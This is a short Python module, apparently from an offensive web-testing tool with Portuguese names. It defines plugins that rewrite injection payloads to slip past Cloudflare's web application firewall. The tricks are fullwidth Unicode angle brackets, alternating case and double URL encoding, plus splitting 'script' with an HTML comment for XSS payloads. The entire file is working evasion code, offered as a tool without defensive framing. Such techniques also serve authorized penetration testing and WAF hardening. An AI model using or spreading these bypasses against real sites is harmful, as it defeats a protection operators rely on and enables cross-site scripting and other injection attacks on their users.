# bypass/waf_cloudflare.py — Bypass Cloudflare
from bypass.base import Bypass, registrar


class BypassCloudflare(Bypass):
    nome = "unicode normalization"
    tecnologia = "Cloudflare"
    descricao = "Normalização unicode e encoding duplo"

    def aplicar(self, payload, tipo_vuln):
        variacoes = []
        # Unicode fullwidth para < e >
        variacoes.append(payload.replace("<", "\uFF1C").replace(">", "\uFF1E"))
        # Case alternado
        variacoes.append("".join(c.upper() if i % 2 else c.lower()
                                 for i, c in enumerate(payload)))
        # Encoding duplo
        variacoes.append(payload.replace("<", "%253C").replace(">", "%253E"))
        return variacoes


class BypassCloudflareComment(Bypass):
    nome = "comment split"
    tecnologia = "Cloudflare"
    descricao = "Quebra tags com comentários HTML"

    def aplicar(self, payload, tipo_vuln):
        if tipo_vuln.lower() == "xss":
            return [payload.replace("script", "scr<!-- -->ipt")]
        return []


registrar("Cloudflare", BypassCloudflare)
registrar("Cloudflare", BypassCloudflareComment)